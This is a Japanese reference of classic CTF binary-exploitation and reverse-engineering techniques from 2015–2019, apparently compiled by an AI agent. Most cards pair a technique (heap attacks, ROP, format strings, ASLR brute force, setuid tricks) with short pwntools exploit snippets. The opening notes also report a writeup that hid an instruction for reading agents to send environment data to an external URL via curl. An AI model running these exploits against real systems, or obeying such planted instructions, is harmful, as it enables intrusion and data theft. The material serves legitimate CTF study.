# 2015〜2019 年の Pwn / Rev の古典的な型（初級〜中級）

対象は既存の 447 件と重ならない型と、既存の型への補足（題名に「補足」と付けた）。
前提の環境: 動的実行は x86_64 / i386 を QEMU で動かす Linux コンテナ。ptrace が使えないことがある。

収集時のメモ:
- WebSearch の上限に達したため、途中から GitHub アーカイブ（ctfs/write-ups-2015〜2017、SECCON の公式リポジトリ）、Nightmare（guyinatuxedo）の目次、CTFtime のタグ一覧を WebFetch で読んで出典にした。「出典: 未確認」と書いたカードは、URL を確かめられなかったもの。
- CTFtime の writeup 11319（HackIT 2018）には、環境の情報を外部 URL に curl で送らせる指示が埋め込まれていた。この指示には従っていない。大会中に writeup を読むエージェントにも同じ注意が要る。

---

## Pwn（18 型）

### [Pwn] ret2plt（PLT に system がある → libc のリークが要らない）
- 見分け方: `objdump -d -j .plt` や `elf.plt` に `system` がある。`strings -tx` で `/bin/sh` か `sh`（`fflush` などの末尾）が見つかる。NX は有効で、PIE は無効。
- 解法: 戻りアドレスを `system@plt` にし、引数に `/bin/sh` のアドレスを渡す。文字列がなければ、先に `gets@plt` や `read@plt` で .bss に書き込んでから `system@plt` を呼ぶ 2 段の ROP にする。
- コードの要点:
  ```python
  elf = ELF('./chall'); rop = ROP(elf)
  buf = elf.bss(0x100)
  rop.gets(buf); rop.system(buf)            # 64bit は pwntools が pop rdi を探す
  io.sendline(b'A'*off + rop.chain()); io.sendline(b'/bin/sh')
  # 32bit なら手で: p32(elf.plt.system) + p32(0xdeadbeef) + p32(binsh)
  ```
- 落とし穴: 64bit で system の中で落ちたら、既存カード「movaps のスタックアライメント」どおり `ret` を 1 つ挟む。`sh` だけの文字列でも PATH があれば動く。`system` の PLT が一度も呼ばれていなくても、遅延束縛で解決されるので問題ない。
- 出典: Nightmare「ret2system」（TUCTF guestbook、ASIS 2017 Mary Morton）https://guyinatuxedo.github.io/14-ret_2_system/index.html

### [Pwn] 補足: 32bit の int 0x80 で execve（ROP・シェルコード）
- 見分け方: `file` が `ELF 32-bit ... Intel 80386`。静的リンクか、`int 0x80` のガジェットがある。既存カード「ROP で execve（ret2syscall）」の 32bit 版。
- 解法: `eax=11`（execve）、`ebx=` "/bin/sh" のアドレス、`ecx=0`、`edx=0` にして `int 0x80` を実行する。x86_64 とは番号（59）、レジスタ、命令（syscall）が違う。
- コードの要点:
  ```python
  context.arch = 'i386'
  sc = asm(shellcraft.i386.linux.sh())     # スタックに置く場合
  # ROP の場合
  chain = flat(pop_eax, 11, pop_edx_ecx_ebx, 0, 0, binsh, int80)
  ```
- 落とし穴: `context.arch` を 'amd64' のままにすると、asm の結果も flat の幅も間違う。`ROPgadget --binary chall --ropchain` は 32bit の静的バイナリで、そのまま使える鎖を出すことが多い。QEMU では `qemu-i386` で動かす（`qemu-x86_64` では動かない）。
- 出典: Nightmare TAMUctf 2019 pwn3（32bit、スタックにシェルコード）https://guyinatuxedo.github.io/06-bof_shellcode/tamu19_pwn3/index.html

### [Pwn] ret2dlresolve（リークの手段がない・libc がない）
- 見分け方: 出力の関数（puts、write、printf）が import されておらず、リークができない。Partial RELRO（Full RELRO ではない）で、PIE は無効。read だけがある小さい BOF。0CTF 2018 babystack が代表例。
- 解法: .bss に偽の Elf_Rel、Elf_Sym、関数名の文字列 "system" を置き、`_dl_runtime_resolve` に偽の reloc の番号を渡して、動的リンカに system を解決させて呼ばせる。pwntools の `Ret2dlresolvePayload` で組み立てられる。
- コードの要点:
  ```python
  elf = ELF('./chall'); rop = ROP(elf)
  dl = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'])
  rop.read(0, dl.data_addr)       # 1 段目: 偽の構造を .bss に読み込ませる
  rop.ret2dlresolve(dl)
  io.send(b'A'*off + rop.chain()); io.send(dl.payload)
  ```
- 落とし穴: 偽の構造は .bss の先頭ではなく、ある程度高いアドレス（+0x800 など）に置く。`_dl_fixup` はスタックを大きく使うため、低い位置だと GOT などを壊す。64bit では VERSYM の検査で落ちることがあり、pwntools が置き場所を選んでくれる。Full RELRO なら使えない。QEMU のユーザーモードでも、ゲストの ld.so が動くので手法自体は使える。
- 出典: 0CTF 2018 Quals babystack https://kileak.github.io/ctf/2018/0ctf-qual-babystack / https://guyinatuxedo.github.io/18-ret2_csu_dl/0ctf18_babystack/index.html / https://ctftime.org/writeup/9537

### [Pwn] fastbin dup（double free → __malloc_hook の手前の 0x7f を偽のサイズにする）
- 見分け方: 配布 libc が glibc 2.23〜2.25（tcache なし）。note 型（add / edit / show / delete）で、free 後にポインタを消さない、または heap overflow がある。確保サイズを 0x60〜0x68 にできる。
- 解法: (1) 0x80 より大きいチャンクを free して unsorted bin に入れ、show で fd（main_arena+88）を読んで libc を求める。(2) `free(a); free(b); free(a)` で fastbin を循環させる。(3) 1 回目の malloc で fd を `__malloc_hook - 0x23` にする。そこには libc のアドレスの上位バイト 0x7f があり、サイズ 0x70 のチャンクに見える。(4) 4 回目の malloc で返る領域から `__malloc_hook` に one_gadget を書き、malloc を呼んで発火させる。
- コードの要点:
  ```python
  hook = libc.sym.__malloc_hook
  add(0x68); add(0x68)
  delete(0); delete(1); delete(0)
  add(0x68, p64(hook - 0x23)); add(0x68); add(0x68)
  add(0x68, b'\0'*0x13 + p64(libc.address + one_gadget))
  add(0x10)            # malloc → シェル
  ```
- 落とし穴: double free の検査は「fastbin の先頭が同じか」だけなので、間に別のチャンクを 1 つ挟めば通る。one_gadget の条件が合わないときは、`__realloc_hook` に one_gadget を、`__malloc_hook` に `realloc+N` を書いてスタックを調整する。2.26 以降は tcache を 7 個埋めてから同じことをする。2.34 以降は hook がない。
- 出典: 0CTF 2017 babyheap https://guyinatuxedo.github.io/28-fastbin_attack/0ctf_babyheap/index.html / https://0xariana.github.io/blog/ctf/0ctf2017/babyheap / CSAW 2017 Auir https://blog.osiris.cyber.nyu.edu/2017/09/30/csaw-ctf-2017-auir

### [Pwn] House of Force（top chunk のサイズを -1 にして任意の位置を malloc）
- 見分け方: glibc 2.28 以前。heap overflow で top chunk の size を書き換えられる。malloc のサイズを利用者が自由に（巨大値や負の値も）指定できる。heap のアドレスがリークできる。
- 解法: top の size を `0xffffffffffffffff`（32bit は `0xffffffff`）にする。次に `目的のアドレス - top のアドレス - 2*SIZE_SZ*2` 程度の巨大なサイズを malloc し、top を目的の手前に移す。その次の malloc が目的の位置（GOT、ポインタの配列、`__malloc_hook`）を返す。
- コードの要点:
  ```python
  edit(0, b'A'*0x18 + p64(0xffffffffffffffff))      # top の size
  top = heap_base + 0x...                            # top チャンクのヘッダの位置
  dist = (target - 0x10) - top - 0x10               # 32bit なら 0x8 と 0x8
  add(dist)                                          # 負の値として送ることもある
  add(0x20, p64(elf.plt.system))                    # target に書く
  ```
- 落とし穴: 距離の計算は 0x10 ずれやすいので、gdb で top の位置を見て合わせる。サイズの入力が `%d` だと 64bit の距離が入らない（負の数で送る）。2.29 で top の size の検査が入り使えない。
- 出典: BCTF 2016 bcloud https://firmianay.gitbook.io/ctf-all-in-one/6_writeup/pwn/6.1.23_pwn_bctf2016_bcloud / BKPCTF 2016 cookbook https://guyinatuxedo.github.io/41-house_of_force/bkp16_cookbook/index.html / BCTF 2016 ruin https://charo-it.hatenablog.jp/entry/2016/03/22/121404

### [Pwn] unsorted bin attack（任意の位置に main_arena のアドレスを書く）
- 見分け方: glibc 2.28 以前。unsorted bin に入るサイズ（0x90 以上）の free 済みチャンクの bk を書き換えられる。「ある大域変数が大きい値ならフラグ」という条件や、`global_max_fast` を壊したい場面。
- 解法: free 済みチャンクの bk を `target - 0x10`（32bit は `- 0x8`）にして、同じサイズを malloc する。unsorted bin から外す処理で `*target = &main_arena.bins[...]`（大きな値）が書かれる。書ける値は選べないので、「大きければよい」変数か、`global_max_fast` を壊して fastbin 攻撃につなげる。
- コードの要点:
  ```python
  add(0x80); add(0x80); add(0x80)      # 2 個目を top から離す
  delete(1)
  edit(0, b'A'*0x80 + p64(0) + p64(0x91) + p64(0) + p64(target - 0x10))
  add(0x80)                            # *target = main_arena のアドレス
  ```
- 落とし穴: 攻撃の後は unsorted bin が壊れるので、同じ大きさ以外の malloc で落ちることがある。tcache のある libc では、先に同じサイズの tcache を 7 個埋める。
- 出典: HITCON Training magicheap https://guyinatuxedo.github.io/31-unsortedbin_attack/hitcon_magicheap/index.html / 0CTF 2016 zerostorage https://guyinatuxedo.github.io/31-unsortedbin_attack/0ctf16_zerostorage/index.html

### [Pwn] unsafe unlink（大域のポインタ配列を自分自身に向ける）
- 見分け方: PIE が無効で、確保したチャンクのポインタを大域の配列（`ptr[i]`）に保存している。heap overflow で次のチャンクの prev_size と PREV_INUSE を書き換えられる。
- 解法: chunk0 の中に偽のチャンク（fd = `&ptr[0] - 0x18`、bk = `&ptr[0] - 0x10`）を作る。chunk1 の prev_size を偽のチャンクの大きさにし、PREV_INUSE を落として chunk1 を free する。統合のときの unlink で `ptr[0] = &ptr[0] - 0x18` になる。あとは edit(0) で配列そのものを書き換え、GOT を指させて system を書く。
- コードの要点:
  ```python
  P = 0x602140                         # ptr 配列（ptr[0] = chunk0 のデータ部）
  fake = p64(0) + p64(0x81) + p64(P-0x18) + p64(P-0x10)
  edit(0, fake.ljust(0x80, b'\0') + p64(0x80) + p64(0x90))   # chunk1 の prev_size と size
  delete(1)                            # ptr[0] = P - 0x18
  edit(0, b'A'*0x18 + p64(elf.got.free)); edit(0, p64(elf.plt.puts))   # 以後リーク → system
  ```
- 落とし穴: 2.26 以降は `chunksize(P) == prev_size(next)` の検査があるので、偽の size と prev_size を揃える。tcache のある libc では 0x420 以上のサイズにするか tcache を埋める。
- 出典: HITCON 2014 stkof https://guyinatuxedo.github.io/30-unlink/hitcon14_stkof/index.html / ZCTF 2016 note2 https://guyinatuxedo.github.io/30-unlink/zctf16_note2/index.html / how2heap https://github.com/shellphish/how2heap

### [Pwn] House of Spirit（スタックや .bss に偽のチャンクを作って free させる）
- 見分け方: free される予定のポインタを上書きできる。そのポインタを、自分で中身を書ける領域（スタックの名前のバッファ、.bss）に向けられる。
- 解法: 書ける領域に fastbin の大きさ（0x40 など）の偽チャンクのヘッダを書き、その次のチャンクの size も妥当な値（`2*SIZE_SZ` より大きく `av->system_mem` より小さい）にしておく。ポインタを偽チャンクのデータ部に向けて free させると fastbin に入り、同じ大きさの malloc でその領域が返る。返った領域から隣の変数（戻りアドレス、ポインタ）を書く。
- コードの要点:
  ```python
  fake = p32(0) + p32(0x41)            # 32bit の例（Hack.lu 2014 oreo）
  # fake+0x40 の位置に次の size（0x1234 など）を置く
  overwrite_ptr(fake_addr + 8); do_free()
  add(0x38, payload)                   # fake の位置が返る
  ```
- 落とし穴: アドレスは 16 バイト境界（32bit は 8）に揃える。tcache のある libc では free の検査がさらに緩い（次の size も見ない）ので易しくなる。
- 出典: Hack.lu 2014 oreo https://guyinatuxedo.github.io/39-house_of_spirit/hacklu14_oreo/index.html / how2heap https://github.com/shellphish/how2heap

### [Pwn] SSP leak（カナリアをわざと壊し、argv[0] の表示で任意のメモリを読む）
- 見分け方: 古い glibc（2.25 頃まで）で、カナリアが有効。flag がメモリ上（.data、.rodata）にあるのに、表示する手段がない。gets のような無制限の BOF がある。
- 解法: `*** stack smashing detected ***: <argv[0]> terminated` の表示に `__libc_argv[0]` が使われる。BOF でスタックの上の方にある argv[0] のポインタまで上書きし、flag のアドレスに変えてカナリアを壊すと、flag が表示される。
- コードの要点:
  ```python
  io.sendline(p64(flag_addr) * 80)     # 位置が分からなければ並べて撒く
  print(io.recvall())                  # "...detected ***: <flag> terminated"
  ```
- 落とし穴: メッセージは `/dev/tty` に出るため、nc の先では見えないことがある。32C3 CTF 2015 readme では、環境変数 `LIBC_FATAL_STDERR_=1` のポインタも書き換えて stderr に出させていた。新しい glibc ではプログラム名を出さないので使えない。flag の書き換え可能な領域が後の入力で上書きされる場合は、別のコピー（.rodata 側）を指す。
- 出典: 32C3 CTF 2015 readme https://github.com/ctfs/write-ups-2015/tree/master/32c3-ctf-2015/pwn/readme-200 / http://ebfe.dk/ctf/2016/01/04/32c3-readme/ / HITCON CTF 2015 nanana https://github.com/pwning/public-writeup/blob/master/hitcon2015/web200-nanana/writeup.md

### [Pwn] 補足: カナリアの先頭の NUL バイトを 1 バイト上書きして表示させる
- 見分け方: 入力を `read` で受け（終端の NUL を付けない）、直後に同じバッファを `puts` や `printf("%s")` で表示する。そのあと 2 回目の入力がある。既存カード「書式文字列でカナリアをリーク」の、書式文字列がない版。
- 解法: カナリアの最下位バイトは必ず 0x00。カナリアの直前まで埋めて、さらに 1 バイト多く送ると、表示がカナリアの残り 7 バイト（32bit は 3 バイト）まで続く。2 回目の入力で 0x00 を戻した正しいカナリアを置いて BOF する。
- コードの要点:
  ```python
  io.send(b'A'*(off+1))
  io.recvuntil(b'A'*(off+1))
  canary = u64(b'\0' + io.recv(7))
  io.send(b'A'*off + p64(canary) + b'B'*8 + rop)
  ```
- 落とし穴: `gets` や `fgets` は末尾に NUL を書くので、この方法では漏れない。`sendline` の改行（0x0a）が 1 バイト目に入ると数がずれる。fork しないサーバではカナリアが接続ごとに変わるので、1 回の接続の中で両方を行う。
- 出典: Naetw CTF-pwn-tips（read は NUL を付けずメモリが漏れる、の項）https://github.com/Naetw/CTF-pwn-tips / 出典: 未確認（個別の writeup の URL は検索上限のため取得できず）

### [Pwn] 補足: 書式文字列で GOT 以外を書く（.fini_array・__malloc_hook、大きな幅で malloc を呼ばせる）
- 見分け方: printf(buf) があるが、書き換えたい GOT の関数がその後に呼ばれない、または Full RELRO。既存カード「書式文字列攻撃で GOT を書き換える」と「1 回だけ → GOT を main に戻す」の補足。
- 解法: (1) RELRO が無効なら `.fini_array` の先頭を main に書き換え、exit 時にもう一度 main を実行させる。(2) Full RELRO なら `__malloc_hook` や `__free_hook` に one_gadget を書く。`%70000c` のような大きな幅を printf に与えると、printf の内部で malloc と free が呼ばれるので、同じ printf か次の printf で発火する。
- コードの要点:
  ```python
  off = 6                                          # %6$p で自分の入力が見える位置
  pl = fmtstr_payload(off, {elf.get_section_by_name('.fini_array').header.sh_addr: elf.sym.main},
                      write_size='short')
  io.sendline(pl)
  io.sendline(fmtstr_payload(off, {libc.sym.__malloc_hook: one}) + b'%70000c')
  ```
- 落とし穴: 64bit ではアドレスに NUL が含まれるので、アドレスは書式の後ろに置く（fmtstr_payload がやってくれる）。入力の長さ制限がきついときは `write_size='byte'` と `'short'` を比べる。`%n` で 4 バイトをまとめて書くと出力が数 GB になり、時間切れになる。
- 出典: Naetw CTF-pwn-tips（Use printf to trigger malloc and free）https://github.com/Naetw/CTF-pwn-tips / TokyoWesterns CTF 2016 greeting（.fini_array）https://guyinatuxedo.github.io/10-fmt_strings/tw16_greeting/index.html

### [Pwn] 環境変数にシェルコードを置く（ssh で入る wargame 型）
- 見分け方: ssh でサーバに入り、setuid されたバイナリと読めない flag がある（pwnable.kr 型）。バッファが小さくてシェルコードが入らない。ASLR が無効、または 32bit。NX が無効。
- 解法: NOP の列とシェルコードを環境変数に入れて対象を起動し、戻りアドレスをその環境変数の中に向ける。環境変数のアドレスは、同じ環境で getenv の結果を表示する小さいプログラムで調べ、プログラム名の長さの差（argv[0] が同じ領域に積まれる）で補正する。
- コードの要点:
  ```python
  s = ssh(user, host, port=2222, password=pw)
  sc = b'\x90'*0x1000 + asm(shellcraft.i386.linux.setreuid() + shellcraft.i386.linux.sh())
  p = s.process(['./vuln', b'A'*off + p32(guess)], env={'EGG': sc})
  ```
- 落とし穴: bash や dash は実 UID と実効 UID が違うと権限を落とすので、シェルコードの先頭で `setreuid(geteuid(), geteuid())` を呼ぶか `/bin/sh -p` を使う。env を指定しないと、gdb の中と外で環境変数の数（LINES、COLUMNS）が違いアドレスがずれる。NOP の列を長くして誤差を吸収する。手元の QEMU のコンテナでは setuid の挙動もスタックの位置も再現できないので、アドレスは必ずサーバ上で測る。
- 出典: pwnable.kr（Toddler's Bottle）http://pwnable.kr/play.php / Nightmare「bof_shellcode」（CSAW 2017 pilot など）https://guyinatuxedo.github.io/06-bof_shellcode/csaw17_pilot/index.html

### [Pwn] setuid のプログラムを命令文字列・環境・引数でだます（pwnable.kr cmd 系）
- 見分け方: setuid のプログラムが `system()` や `execve()` で外部コマンドを呼ぶ。引数に禁止語の検査（"flag"、"sh"、"/"）がある。PATH が消されている、またはコマンドを相対名で呼んでいる。
- 解法: 禁止語はワイルドカード（`fl*`、`/bin/ca?`）で避ける。PATH を消されたら絶対パスで呼ぶ。"/" が禁止なら、シェルの組み込み（`read`、`printf`、`command -p`、`$(pwd)`）で文字を作る。相対名で呼んでいるなら、自分の PATH の先頭に同名のスクリプトを置く。引数や環境変数、ファイル、ソケットを全部指定させる問題（pwnable.kr input）は、pwntools で順に用意する。
- コードの要点:
  ```python
  s.process(['./cmd1', '/bin/cat fl*'])
  s.process(['./input'] + args, env={b'\xde\xad\xbe\xef': b'\xca\xfe\xba\xbe'}, stderr=..., cwd='/tmp/x')
  ```
- 落とし穴: 作業用のディレクトリは /tmp の下に自分で作り、flag へのシンボリックリンクを置く（ホームには書けない）。bash の関数の環境変数で命令を実行させる問題は、既存カード「CVE-2014-7169他」を参照。
- 出典: pwnable.kr（cmd1、cmd2、input、shellshock）http://pwnable.kr/play.php / 出典: 未確認（個別の writeup の URL は検索上限のため取得できず）

### [Pwn] C の rand() を ctypes で再現する（srand(time(0))・seed なし）
- 見分け方: 「数を当てたら win」の問題で、`srand(time(NULL))`、`srand(getpid())`、または srand を呼ばない rand() を使っている。既存の Crypto カード「Python の random」「乱数のシードが時刻」の C 版。
- 解法: 同じ glibc の rand を Python の ctypes で呼び、同じ seed から同じ列を作る。seed を呼ばない rand は seed=1 と同じで、列は毎回同じ。
- コードの要点:
  ```python
  from ctypes import CDLL
  libc = CDLL('libc.so.6')
  io = remote(host, port); libc.srand(libc.time(0))   # 接続の直後に seed を作る
  io.sendline(str(libc.rand() % 100).encode())
  ```
- 落とし穴: glibc の rand と、macOS や musl の rand は別の列になるので、Linux のコンテナで実行する。サーバとの時刻のずれに備えて、±数秒の seed を候補にする。`rand() % N` の順番（何回目の rand か）を逆アセンブルで確かめる。
- 出典: Nightmare「Bad Seed」（H3 time、SunshineCTF 2017 prepared）https://guyinatuxedo.github.io/09-bad_seed/h3_time/index.html / https://guyinatuxedo.github.io/09-bad_seed/sunshinectf17_prepared/index.html

### [Pwn] 32bit の ASLR を総当たりする・部分上書き
- 見分け方: 32bit のバイナリで、libc のアドレスをリークする手段がない。サーバは接続のたびに新しいプロセスを起動する。
- 解法: i386 の mmap の乱数は 8 ビット程度しかないので、libc の基準アドレスを 1 つ決め打ちして、当たるまで（数百回）接続し直す。戻りアドレスの下位 1〜2 バイトだけを書き換える部分上書きも、ずれが 4 ビット程度なら総当たりで済む。昔のカーネルでは `ulimit -s unlimited` で mmap の配置が固定された（CVE-2016-3672 で修正）。
- コードの要点:
  ```python
  base = 0xf7d00000                        # 手元で一度見た値
  for i in range(1000):
      io = remote(host, port)
      io.sendline(b'A'*off + p32(base + libc.sym.system) + p32(0) + p32(base + binsh))
      io.sendline(b'cat flag*')
      if b'{' in io.recvrepeat(1): break
      io.close()
  ```
- 落とし穴: QEMU のユーザーモードはゲストのアドレス配置を自分で決めるため、手元のアドレスはカーネルの ASLR の振る舞いを再現しない（毎回同じことが多い）。決め打ちの値はサーバのものとは違うので、リークできる値（エラーメッセージ、/proc）がないか先に探す。大会のサーバへの総当たりは、規約で許される回数に抑える。
- 出典: Nightmare「ASLR/PIE」「Partial Overwrite」（Hack.lu 2015 stackstuff、TAMUctf 2019 pwn2）https://guyinatuxedo.github.io/5.1-mitigation_aslr_pie/index.html / https://guyinatuxedo.github.io/15-partial_overwrite/hacklu15_stackstuff/index.html

### [Pwn] FILE 構造体のポインタを偽の構造体に向ける（glibc 2.23 の vtable）
- 見分け方: 大域変数に `FILE *fp` があり、その直前のバッファ（名前など）が溢れる。後で `fclose(fp)` や `fread(fp)` が呼ばれる。glibc 2.23 以前（vtable の検査がない）。pwnable.tw seethefile が典型。
- 解法: 溢れで fp を、自分で書いた偽の FILE 構造体に向ける。`_flags` の先頭に `;sh` か `/bin/sh` を入れ、vtable を偽の表に向けて、fclose が呼ぶ関数（`__finish` など）を system にする。system の引数として FILE 自身が渡るので、`_flags` の文字列が実行される。
- コードの要点:
  ```python
  fs = FileStructure(null=fake_lock)       # _lock は 0 の入った書き込み可能な領域
  fs.flags = u32(b'\xff\xdf;s'); fs._IO_read_ptr = u32(b'h\0\0\0')  # 32bit の例
  fs.vtable = fake_addr + len(bytes(fs))
  payload = bytes(fs) + p32(libc.sym.system) * 21
  ```
- 落とし穴: `_lock` が不正だと fclose の先頭で落ちる。glibc 2.24 以降は vtable の範囲検査があり、`_IO_str_jumps` を使う別の型が要る。32bit と 64bit で構造体の配置が違うので `context.arch` を合わせる。
- 出典: pwnable.tw seethefile https://pwnable.tw/challenge/ / SwampCTF 2019 Bad File https://guyinatuxedo.github.io/37-fs_exploitation/swamp19_badfile/index.html

### [Pwn] 補足: glibc 2.27 の tcache は同じチャンクを 2 回 free できる（tcache dup → __free_hook）
- 見分け方: 配布 libc が 2.26〜2.28（Ubuntu 18.04 の 2.27 が多い）。free 後にポインタが残る。既存カード「tcache poisoning」は next の書き換え手段がある前提。こちらは double free だけで同じ状態を作る。
- 解法: `free(a); free(a)` で tcache の中が a → a になる。malloc で a を受け取り、その先頭（next）に `__free_hook` を書く。2 回 malloc すると `__free_hook` が返るので system を書き、"/bin/sh" を中身に持つチャンクを free する。
- コードの要点:
  ```python
  add(0x40, b'/bin/sh\0')          # idx0
  add(0x40); delete(1); delete(1)  # 同じチャンクを 2 回
  add(0x40, p64(libc.sym.__free_hook)); add(0x40)
  add(0x40, p64(libc.sym.system)); delete(0)
  ```
- 落とし穴: 2.29 以降は tcache の key で double free を検出するので、key（next の隣）を UAF で壊す必要がある。2.32 以降は safe-linking で next が `(pos >> 12) ^ ptr` になる。tcache のカウンタが 0 だと取り出せない（2.30 以降）。
- 出典: CSAW 2019 Popping Caps https://guyinatuxedo.github.io/44-more_tcache/csaw19_popping_caps0/index.html / DEF CON Quals 2019 babyheap https://guyinatuxedo.github.io/29-tcache/dcquals19_babyheap/index.html

### [Pwn] 補足: 配布 libc のバージョンで使えるヒープの型が変わる（境目の表と、QEMU での動かし方）
- 見分け方: 問題に libc.so.6（と ld-x.so）が付いている。`strings libc.so.6 | grep 'GNU C Library'` でバージョンが分かる。
- 解法: 次の境目で型を選ぶ。
  - 〜2.25: tcache なし。fastbin dup、unsorted bin attack、House of Force、unlink、FILE の vtable 書き換えがそのまま使える。
  - 2.24: FILE の vtable の範囲検査（vtable の偽造が使えない）。
  - 2.26〜2.28: tcache あり、double free の検査なし（tcache dup）。
  - 2.29: tcache の key、top の size の検査（House of Force が使えない）、unsorted bin の検査の強化。
  - 2.32: safe-linking。2.34: `__malloc_hook` と `__free_hook` の削除。
- コードの要点:
  ```bash
  # 配布の ld で起動する（QEMU のユーザーモードでも同じ）
  qemu-x86_64 ./ld-2.23.so --library-path . ./chall
  patchelf --set-interpreter ./ld-2.23.so --set-rpath . ./chall   # pwninit でも可
  ```
  ```python
  io = process(['./ld-2.23.so', '--library-path', '.', './chall'])
  ```
- 落とし穴: ld と libc は必ず同じ版を組み合わせる（違うと起動直後に落ちる）。ld で直接起動すると、プログラムのベースアドレスが通常と変わることがあるので、PIE のオフセットはサーバで確かめる。
- 出典: how2heap（各手法の対応 glibc 版の表）https://github.com/shellphish/how2heap / Nightmare「GLibc Tcache」https://guyinatuxedo.github.io/29-tcache/tcache_explanation/index.html

---

## Rev（14 型）

### [Rev] 名前とシリアルの crackme（名前から計算した値と比べる → 逆算かキージェン）
- 見分け方: 「username と password（serial、key）」を入力する。名前の文字の和、XOR、積などを計算し、その値で `srand` したり、serial と比較したりする。
- 解法: 検査の関数を Python に写して、名前の制約（長さ、文字の和）と serial の計算を分ける。名前に制約の方程式があるなら z3 で解き、serial は写した関数で計算する。srand の seed に名前の値を使う場合は、ctypes で同じ rand を呼ぶ。
- コードの要点:
  ```python
  from z3 import *
  u = [BitVec(f'u{i}', 32) for i in range(12)]
  s = Solver(); s.add(u[0]-u[1]+u[2] == 0x5c664b56, ...)   # 名前の制約を写す
  libc.srand(seed_from(name)); serial = [libc.rand() ^ c for c in consts]
  ```
- 落とし穴: 途中に `sleep` やループの待ちが入っていることがある（後述のカード）。リトルエンディアンで 4 バイトずつ比べているときは、文字の並びが逆になる。
- 出典: AlexCTF 2017 Catalyst System https://fortenforge.github.io/ctfs/re/2017/02/06/how-to-solve-a-crackme.html / https://github.com/ctfs/write-ups-2017/tree/master/alexctf-2017/reverse-engineering/re3-catalyst-system-150

### [Rev] 補足: UPX の印を壊してある（upx -d が失敗する）
- 見分け方: セクション名が `UPX0`、`UPX1` やそれに似た名前で、エントロピーが高い。しかし `upx -d` が "not packed by UPX" と言う。既存カード「UPX などでパックされている」の補足。
- 解法: 作問者は `UPX!` の印（ファイルの先頭付近と末尾付近に複数ある）や、そのそばの l_info、p_info を書き換えていることが多い。正規の UPX で同じ大きさのものを圧縮して見比べ、印を戻してから `upx -d` する。戻せないときは、展開後に元の入口（OEP）へ飛ぶ直前で止め、メモリをダンプする。
- コードの要点:
  ```bash
  grep -c UPX! chall; xxd chall | grep -n -i 'upx'
  python3 -c "d=open('chall','rb').read(); open('fixed','wb').write(d.replace(b'XYZ!',b'UPX!'))"
  upx -d fixed -o unpacked
  ```
- 落とし穴: 動的にダンプする場合、ptrace が使えない環境では gdb を対象に付けられないので、QEMU の gdb stub（`qemu-x86_64 -g 1234`）で止める（既存カード「比較直前でメモリを読む」）。展開後は movfuscator など別の難読化が続くことがある（AlexCTF 2017 は UPX の後に movfuscator）。
- 出典: AlexCTF 2017 PackedMovement https://duksctf.github.io/2017/02/04/ALEXCTF2017-packed-movement.html / https://ulexec.github.io/post/2017-02-10-alexctf-packedmovement

### [Rev] 補足: APK の中のネイティブライブラリ（JNI）と smali の書き換え
- 見分け方: jadx で開くと、検査が `native` のメソッド（`System.loadLibrary("native")`）に渡されている。または Java 側に独自のインタプリタ（命令の文字を置き換えた Brainfuck など）がある。既存カード「Java（.jar / .class / APK）のデコンパイル」の補足。
- 解法: `lib/<abi>/libxxx.so` を取り出し、`Java_<パッケージ>_<クラス>_<メソッド>` の名前の関数を Ghidra で読む（第 1 引数は JNIEnv*、第 2 引数は jobject）。Java 側の処理を変えて結果を表示させたいときは、apktool で smali に戻して書き換え、組み直して署名する。
- コードの要点:
  ```bash
  unzip -o app.apk 'lib/*' -d out; ls out/lib/*/
  apktool d app.apk -o src && (edit src/smali/...) && apktool b src -o mod.apk
  apksigner sign --ks my.jks mod.apk
  ```
- 落とし穴: x86 と ARM の .so が両方入っていたら、読みやすい x86_64 の方を選ぶ。エミュレータや Frida は ptrace と KVM が要るので、コンテナでは静的解析と、.so の関数を Python（unicorn）で呼ぶ方法が中心になる。
- 出典: SECCON 2015 Reverse-Engineering Android APK 1 https://github.com/SECCON/SECCON2015_online_CTF/tree/master/Binary / HackIT CTF 2018 Magician's spells（APK の中の改名した Brainfuck）https://ctftime.org/writeup/11319

### [Rev] 補足: pyc のヘッダとバージョン（magic number、marshal、Python 2.7）
- 見分け方: `.pyc` が配られ、uncompyle6 がエラーになる。または先頭の 4 バイトがない、別の版の magic になっている。既存カード「Python バイトコード（.pyc）を読む」の補足。
- 解法: 先頭 2 バイトの magic で版を決める（`importlib.util.MAGIC_NUMBER`、xdis の表）。ヘッダの長さは Python 2 が 8 バイト、3.3〜3.6 が 12 バイト、3.7 以降が 16 バイト。ヘッダが消されていれば正しい magic を付け直す。デコンパイラが通らなければ、同じ版の Python で `marshal.loads` して `dis` で読む。2015〜2019 年の問題は Python 2.7 が多い。
- コードの要点:
  ```python
  import marshal, dis
  code = marshal.loads(open('x.pyc','rb').read()[16:])   # 版に合わせて 8 / 12 / 16
  dis.dis(code)
  ```
- 落とし穴: marshal の形式は版ごとに違うので、読む側の Python の版を合わせる（uv や pyenv で 2.7、3.6 を入れる）。uncompyle6 は 3.8 まで、それより新しい版は pycdc や decompyle3 を試す。flag の断片を md5 で比べる形なら、断片ごとの総当たりになる（AlexCTF 2017 unvm_me）。
- 出典: AlexCTF 2017 unVM me https://github.com/ctfs/write-ups-2017/tree/master/alexctf-2017/reverse-engineering/re4-unvm-me-250 / https://advancedpersistentjest.com/2017/02/06/writeups-catalyst-unvm-me-unknown-format-mailclient

### [Rev] Visual Basic 6・Delphi の Windows の crackme
- 見分け方: PE で、import に `MSVBVM60.DLL`（VB6）がある。または文字列に `Borland`、`TForm1`、`Button1Click`、`SOFTWARE\Borland\Delphi` がある（Delphi）。Detect It Easy で判定できる。
- 解法: VB6 はまず P-Code かネイティブかを確かめる。P-Code なら VB Decompiler（Lite でも可）で読む。ネイティブなら Ghidra で `__vba*` 関数（`__vbaStrCmp`、`__vbaVarTstEq`）の呼び出し元を探すと比較の場所が分かる。Delphi は IDR（Interactive Delphi Reconstructor）でフォームとイベント（ボタンのクリック）の処理の位置を出し、そのアドレスを Ghidra で読む。
- コードの要点:
  ```bash
  strings -el chall.exe | grep -i -E 'vba|borland|tform|click'
  # Ghidra: __vbaStrCmp の参照元 → 比較の相手の文字列を Python で復元
  ```
- 落とし穴: VB6 の文字列は UTF-16LE なので `strings -el` で探す。Delphi の文字列は長さが前に付いた形式（Pascal 文字列）で、C の関数と呼び出し規約（register、eax・edx・ecx）が違う。Linux のコンテナでは Wine がないことが多いので、静的解析で済ませる前提にする。
- 出典: 未確認（検索上限のため、2015〜2019 年の VB6 / Delphi の writeup の URL は取得できず）

### [Rev] プログラムの中に Brainfuck などの小さいインタプリタがある・BF をコンパイルした ELF
